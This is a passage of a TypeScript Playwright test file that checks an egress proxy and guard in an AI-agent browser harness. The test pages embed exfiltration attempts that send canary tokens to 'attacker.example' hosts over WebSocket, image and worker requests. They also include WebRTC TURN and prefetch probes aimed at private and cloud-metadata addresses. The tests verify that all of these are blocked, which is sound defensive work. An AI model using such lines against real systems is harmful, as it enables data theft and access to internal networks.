    expect(held.arrived).not.toContain('GET /fedcm.json?c=AP-CANARY-FEDCM12345');
    expect(held.carried).toContain(
      `A request carrying the canary was blocked before it reached the network: ${other.url}/fedcm.json.`,
    );
    expect(held.findings.filter((finding) => finding.startsWith('canary_leak'))).toEqual([]);
    const after = await receivedFrom(egressLaunchOptions(proxy), attempt);
    expect(after.arrived).toEqual([]);
  });
});

describe('two ways out that interception never sees: what the proxy holds them to', () => {
  // Neither of these passes request interception, and this Chromium has no switch that removes
  // either. (The guard takes WebRTC out of every frame: see below. These tests hold the proxy as the
  // line behind that.) Both go through the proxy, which refuses a private address, carries only
  // HTTPS and HTTP, and puts every plain request to the run's rules.
  async function drive(body: string): Promise<{ blocked: string[]; seen: string[]; leaks: string[] }> {
    const site = await serve(() =>
      html(`<!doctype html><title>Out</title><main><h1>Out</h1><a href="/">Home</a>${body}</main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${site.url}/`, [{ click: 'Home' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await adapter.step();
      await page.waitForTimeout(3500);
      const { findings } = await adapter.evidence();
      const blocked = findings
        .filter((finding) => finding.kind === 'private_address_blocked')
        .map((finding) => finding.detail);
      // The page's own doing: logged, not a finding against the agent.
      expect(findings.map((finding) => finding.kind)).not.toContain('canary_leak');
      const leaks = networkLog(adapter)
        .filter((entry) => entry.code === 'page_script_carried_canary')
        .map((entry) => entry.reason ?? '');
      const seen = networkLog(adapter)
        .filter((entry) => entry.seen !== 'connection' && !entry.url.startsWith(site.url))
        .map((entry) => entry.url);
      await adapter.stop();
      return { blocked, seen, leaks };
    } finally {
      await context.close();
      await site.close();
    }
  }

  test('WebRTC over TCP goes through the proxy: a private address is refused, and a relay is sent nothing', async () => {
    let bytes = 0;
    const open = new Set<Socket>();
    const relay = createTcpServer((socket) => {
      open.add(socket);
      socket.on('close', () => open.delete(socket));
      socket.on('error', () => undefined);
      socket.on('data', (chunk: Buffer) => {
        bytes += chunk.length;
      });
    });
    await new Promise<void>((listening) => relay.listen(0, '127.0.0.1', listening));
    const { port } = relay.address() as AddressInfo;
    // The guard takes WebRTC out of every frame (tested below), so this page is opened without it:
    // what is tested here is the proxy alone, the second line if WebRTC were ever there.
    const site = await serve(() =>
      html(`<!doctype html><title>Out</title><main><h1>Out</h1><script>
const connection = new RTCPeerConnection({ iceServers: [
  { urls: 'turn:10.0.0.1:3478?transport=tcp', username: 'u', credential: 'x' },
  { urls: 'turn:169.254.169.254:3478?transport=tcp', username: 'u', credential: 'x' },
  { urls: 'turn:127.0.0.1:${port}?transport=tcp', username: 'AP-CANARY-WEBRTC1234', credential: 'x' },
] });
connection.createDataChannel('probe');
connection.createOffer().then((offer) => connection.setLocalDescription(offer));
</script></main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    const from = proxy.connections.length;
    try {
      const page = await context.newPage();
      await page.goto(`${site.url}/`);
      await page.waitForTimeout(3500);
      const asked = proxy.connections
        .slice(from)
        .filter((entry) => entry.port === 3478 || entry.port === port);
      // The private addresses were refused by the proxy.
      for (const host of ['10.0.0.1', '169.254.169.254']) {
        expect(asked.filter((entry) => entry.host === host).map((entry) => entry.outcome)).toEqual(
          expect.arrayContaining(['blocked']),
        );
        expect(asked.filter((entry) => entry.host === host && entry.outcome === 'allowed')).toEqual([]);
      }
      // The third address is not private, so the tunnel was granted. What came down it was neither
      // TLS nor HTTP, so it was closed before the relay was dialled: not one byte reached it.
      expect(asked).toContainEqual({
        via: 'tunnel',
        host: '127.0.0.1',
        port,
        outcome: 'blocked',
        reason: `A connection to 127.0.0.1:${port} was closed: it carried neither HTTPS nor HTTP, and a page needs nothing else.`,
      });
      expect(bytes).toBe(0);
    } finally {
      await context.close();
      await site.close();
      await new Promise<void>((closed) => {
        relay.close(() => closed());
        for (const socket of open) socket.destroy();
      });
    }
  });

  test('a speculation-rules prefetch goes through the proxy: nothing private is reached, and a canary in its address is refused', async () => {
    other.requests.length = 0;
    const from = proxy.connections.length;
    const { seen, leaks } = await drive(
      `<script type="speculationrules">{"prefetch":[{"source":"list","urls":["http://10.0.0.1/admin","${other.url}/speculated?c=AP-CANARY-SPECRULE12","${other.url}/plain-read"]}]}</script>`,
    );
    const asked = proxy.connections.slice(from);
    expect(asked.filter((entry) => entry.host === '10.0.0.1' && entry.outcome === 'allowed')).toEqual([]);
    // Interception never showed the prefetch to the guard, but the proxy put its address to the
    // guard's rules: the canary did not leave, and the leak is recorded.
    expect(seen).toEqual([]);
    expect(other.requests).not.toContain('GET /speculated?c=AP-CANARY-SPECRULE12');
    expect(leaks).toContain(
      `A request carrying the canary was blocked before it reached the network: ${other.url}/speculated.`,
    );
    // A plain read from another site is allowed, as it is from a page, so that stores render.
    expect(other.requests).toContain('GET /plain-read');
  });
});

describe('a canary in a host name: the browser writes it in small letters, and it is still caught', () => {
  test('in a sub-resource, a page socket and a worker socket: refused and recorded before the name is looked up', async () => {
    // A proxy of its own, whose name lookups are counted. No name resolves, so nothing leaves.
    const { HostChecker } = await import('./hosts.ts');
    const looked: string[] = [];
    const hosts = new HostChecker({
      allowLocalhost: true,
      lookup: async (host) => {
        looked.push(host);
        throw new Error('no such name');
      },
    });
    const counted = await startEgressProxy({ allowLocalhost: true, hosts });
    const started = await chromium.launch(egressLaunchOptions(counted));
    const site = await serve((path) =>
      path === '/w.js'
        ? script(`new WebSocket('ws://AP-CANARY-WORKERNAME.attacker.example/x');`)
        : html(`<!doctype html><title>Names</title><main><h1>Names</h1><a href="/">Home</a>
<img src="http://AP-CANARY-IMAGENAME1.attacker.example/pixel.png" alt="">
<script>new Worker('/w.js'); new WebSocket('ws://AP-CANARY-PAGENAME12.attacker.example/x');</script></main>`),
    );
    const context = await started.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, counted);
    try {
      const page = await context.newPage();
      const [journey, agent] = journeyFor(`${site.url}/`, [{ click: 'Home' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      // The page and its worker did this, not the agent: each is logged as the page script's.
      const leaks = async (): Promise<string[]> =>
        [
          ...new Set(
            networkLog(adapter)
              .filter((entry) => entry.code === 'page_script_carried_canary')
              .map((entry) => entry.reason ?? ''),
          ),
        ].sort();
      const deadline = Date.now() + 10_000;
      while ((await leaks()).length < 3 && Date.now() < deadline) await page.waitForTimeout(100);
      const found = await leaks();
      expect((await adapter.evidence()).findings.map((finding) => finding.kind)).not.toContain('canary_leak');
      await adapter.stop();
      expect(found).toEqual(
        [
          'A request to a name carrying the canary was blocked before the name was looked up: http://ap-canary-imagename1.attacker.example/pixel.png.',
          'A request to a name carrying the canary was blocked before the name was looked up: http://ap-canary-pagename12.attacker.example/x.',
          'A request to a name carrying the canary was blocked before the name was looked up: https://ap-canary-workername.attacker.example:80/.',
        ].sort(),
      );
      expect(looked.filter((name) => /canary/i.test(name))).toEqual([]);
    } finally {
      await context.close();
      await started.close();
      await counted.close();
      await site.close();
    }
  });
});

describe('what the guard takes out of every frame, and what the browser is started without', () => {
  // Each is shown against a page the guard is not installed on (or a browser started without the
  // switch), so that the test shows the thing exists and is taken away, not merely that nothing ran.
  const proxyOnly = (): LaunchOptions => ({ proxy: { server: proxy.server, bypass: '<-loopback>' } });

  /** Open `body` on a page of its own, with or without the guard, and let `inspect` look at it. */
  async function openPage<T>(
    body: string,
    guarded: boolean,
    inspect: (page: Page, site: Origin) => Promise<T>,
  ): Promise<T> {
    const site = await serve(() =>
      html(`<!doctype html><title>Frames</title><main><h1>Frames</h1><a href="/">Home</a>${body}</main>`),
    );
    const context = await browser.newContext({ serviceWorkers: 'block', acceptDownloads: false });
    bindEgress(context, proxy);
    try {
      const page = await context.newPage();
      if (!guarded) {
        await page.goto(`${site.url}/`);
        await page.waitForTimeout(2500);
        return await inspect(page, site);
      }
      const [journey, agent] = journeyFor(`${site.url}/`, [{ click: 'Home' }]);
      const adapter = createAdapter('scripted');
      await adapter.start(journey, { page, journey, agent, model: null, runDir: '', allowLocalhost: true });
      await adapter.step();
      await page.waitForTimeout(2500);
      const seen = await inspect(page, site);
      await adapter.stop();
      return seen;
    } finally {
      await context.close();
      await site.close();
    }
  }

  /**
   * A page that asks, in itself and in four kinds of frame inside it, whether each name exists:
   * a frame with no address, one with its own document written in, one made by the page's script
   * and read at once, and one inside that. `PROBE` is run in each window that has the name.
   */
  function everyFrame(names: string[], probe = ''): string {
    return `<iframe id="empty" title="Empty"></iframe><iframe id="written" title="Written" srcdoc="<p>inside</p>"></iframe>
<script>
const names = ${JSON.stringify(names)};
const made = document.createElement('iframe');
document.body.append(made);
const inner = made.contentDocument.createElement('iframe');
made.contentDocument.body.append(inner);
const look = (w) => names.map((name) => typeof w[name]).join(',');
window.early = [look(window), look(made.contentWindow), look(inner.contentWindow)];
for (const w of [window, made.contentWindow, inner.contentWindow]) {
  try { ${probe} } catch (error) {}
}
</script>`;
  }

  const seenInFrames = (page: Page, names: string[]): Promise<string[]> =>
    page.evaluate((list) => {
      const look = (w: Window): string =>
        list.map((name) => typeof (w as unknown as Record<string, unknown>)[name]).join(',');
      const frame = (id: string): Window =>
        (document.getElementById(id) as HTMLIFrameElement).contentWindow as Window;
      const early = (window as unknown as { early: string[] }).early;
      return [...early, look(frame('empty')), look(frame('written'))];
    }, names);

  test('WebRTC is not there to call, in the page or in any frame in it: the TURN probe asks the proxy for nothing', async () => {
    let bytes = 0;
    const open = new Set<Socket>();
    const relay = createTcpServer((socket) => {
      open.add(socket);
      socket.on('close', () => open.delete(socket));
      socket.on('error', () => undefined);
      socket.on('data', (chunk: Buffer) => {
        bytes += chunk.length;
      });
    });
    await new Promise<void>((listening) => relay.listen(0, '127.0.0.1', listening));
    const { port } = relay.address() as AddressInfo;
    const names = ['RTCPeerConnection', 'webkitRTCPeerConnection', 'RTCDataChannel'];
    const probe = `const c = new w.RTCPeerConnection({ iceServers: [{ urls: 'turn:127.0.0.1:${port}?transport=tcp', username: 'AP-CANARY-WEBRTC1234', credential: 'x' }] });
  c.createDataChannel('probe');
  c.createOffer().then((offer) => c.setLocalDescription(offer));`;
    const askedForRelay = (from: number): string[] =>
      proxy.connections
        .slice(from)
        .filter((entry) => entry.port === port)
        .map((entry) => `${entry.via} ${entry.outcome}`);
    try {
      // Without the guard the page has WebRTC in every frame, and the probe asks the proxy for the relay.
      let from = proxy.connections.length;
      const before = await openPage(everyFrame(names, probe), false, (page) => seenInFrames(page, names));
      expect(before).toEqual(Array(5).fill('function,function,function'));
      expect(askedForRelay(from).length).toBeGreaterThan(0);

      // With the guard, no frame has it, so nothing is asked for and the relay is sent nothing.
      from = proxy.connections.length;
      const after = await openPage(everyFrame(names, probe), true, (page) => seenInFrames(page, names));
      expect(after).toEqual(Array(5).fill('undefined,undefined,undefined'));
      expect(askedForRelay(from)).toEqual([]);
      expect(bytes).toBe(0);
    } finally {
      await new Promise<void>((closed) => {
        relay.close(() => closed());
        for (const socket of open) socket.destroy();
      });
    }
  });

  test('a payment request cannot be made: PaymentRequest is not there, in the page or in any frame in it', async () => {
    const names = ['PaymentRequest'];
    // A page served from this machine is a secure page, so without the guard it has the function.
    const before = await openPage(everyFrame(names), false, (page) => seenInFrames(page, names));
    expect(before).toEqual(Array(5).fill('function'));
    const after = await openPage(everyFrame(names), true, (page) => seenInFrames(page, names));
    expect(after).toEqual(Array(5).fill('undefined'));
  });

  test('reporting: the headers that ask for reports never reach the page, and the browser queues no report', async () => {
    const asked: string[] = [];
    const reporter = createServer((message, reply) => {
      asked.push(`${message.method} ${message.url}`);
      const self = `http://127.0.0.1:${(reporter.address() as AddressInfo).port}`;
      reply.setHeader('NEL', '{"report_to":"g","max_age":600,"success_fraction":1}');
      reply.setHeader('Report-To', `{"group":"g","max_age":600,"endpoints":[{"url":"${self}/reports"}]}`);
      reply.setHeader('Reporting-Endpoints', `default="${self}/reports"`);
      if (message.url === '/headers') return reply.end('ok');
      reply.setHeader('content-type', 'text/html');
      reply.setHeader('Content-Security-Policy-Report-Only', "img-src 'none'; report-to default");
      reply.end(`<!doctype html><title>Reports</title><main><h1>Reports</h1><a href="/">Home</a><img src="/img.png" alt="">
<script>fetch('/headers').then((r) => { window.heard = ['nel', 'report-to', 'reporting-endpoints'].map((name) => r.headers.get(name)); });</script></main>`);
    });
    await new Promise<void>((listening) => reporter.listen(0, '127.0.0.1', listening));
    const url = `http://127.0.0.1:${(reporter.address() as AddressInfo).port}/`;

    /** What the page's script could read, and the reports the browser queued, as DevTools reports them. */
    async function visit(
      options: LaunchOptions | null,
      guarded: boolean,
    ): Promise<{ heard: (string | null)[]; queued: string[] }> {
      const started = options ? await chromium.launch(options) : browser;
      const context = await started.newContext({ serviceWorkers: 'block', acceptDownloads: false });
      bindEgress(context, proxy);
      try {
        const page = await context.newPage();
        const devtools = await context.newCDPSession(page);
        const queued: string[] = [];
        devtools.on('Network.reportingApiReportAdded', (event) => queued.push(event.report.type));
        await devtools.send('Network.enable');
        await devtools.send('Network.enableReportingApi', { enable: true });
        const adapter = createAdapter('scripted');
        if (guarded) {
          const [journey, agent] = journeyFor(url, [{ click: 'Home' }]);
          await adapter.start(journey, {
            page,
            journey,
            agent,
            model: null,
            runDir: '',
            allowLocalhost: true,
          });
        } else {
          await page.goto(url);
        }
        await page.waitForFunction(() => Array.isArray((window as unknown as { heard?: unknown }).heard));
        await page.waitForTimeout(1500);
        const heard =
          (await page.evaluate(() => (window as unknown as { heard: (string | null)[] }).heard)) ?? [];
        if (guarded) await adapter.stop();
        return { heard, queued };
      } finally {
        await context.close();
        if (options) await started.close();
      }
    }

    try {
      // Started without the harness's switches, the browser queues a report for the page's
      // policy, and the page can read the headers that set up where reports go.
      const open = await visit(proxyOnly(), false);
      expect(open.queued).toEqual(['csp-violation']);
      expect(open.heard.every((value) => typeof value === 'string')).toBe(true);
      // Started as the harness starts it, the browser has no reporting at all: nothing is queued,
      // so nothing can be sent later by the browser itself, which interception would never see.
      const switched = await visit(null, false);
      expect(switched.queued).toEqual([]);
      // And with the guard, the headers are taken out of every answer before the page gets it.
      const guarded = await visit(null, true);
      expect(guarded.heard).toEqual([null, null, null]);
      expect(guarded.queued).toEqual([]);
      expect(asked.filter((line) => line.includes('/reports'))).toEqual([]);
    } finally {
      await new Promise<void>((closed) => {
        reporter.close(() => closed());
        reporter.closeAllConnections();
      });
    }
  });

  test("prerendering is off in every page the harness drives, and a prerender's fallback fetch is held by the proxy", async () => {
    const statuses: string[] = [];
    // A prerender is only ever of the page's own site.
    const reached = await openPage(
      `<script type="speculationrules">{"prerender":[{"source":"list","urls":["/prerendered?c=AP-CANARY-PRERENDR1"]}]}</script>`,
      true,
      async (page, site) => {
        const devtools = await page.context().newCDPSession(page);
        devtools.on('Preload.prerenderStatusUpdated', (event) =>
          statuses.push(`${event.status} ${event.prerenderStatus ?? ''}`.trim()),
        );
        await devtools.send('Preload.enable');
        // Ask again, now that DevTools is listening, so the status is reported.
        await page.reload();
        await page.waitForTimeout(2000);
        return site.requests.filter((line) => line.includes('/prerendered'));
      },
    );
    expect(statuses).toContain('Failure PrerenderingDisabledByDevTools');
    expect(statuses.filter((status) => /^(Running|Ready|Success)/.test(status))).toEqual([]);
    // The browser may still fetch the address it was asked to prerender, through the proxy, which
    // puts it to the run's rules: the canary in it was refused there.
    expect(reached).toEqual([]);
  });
});
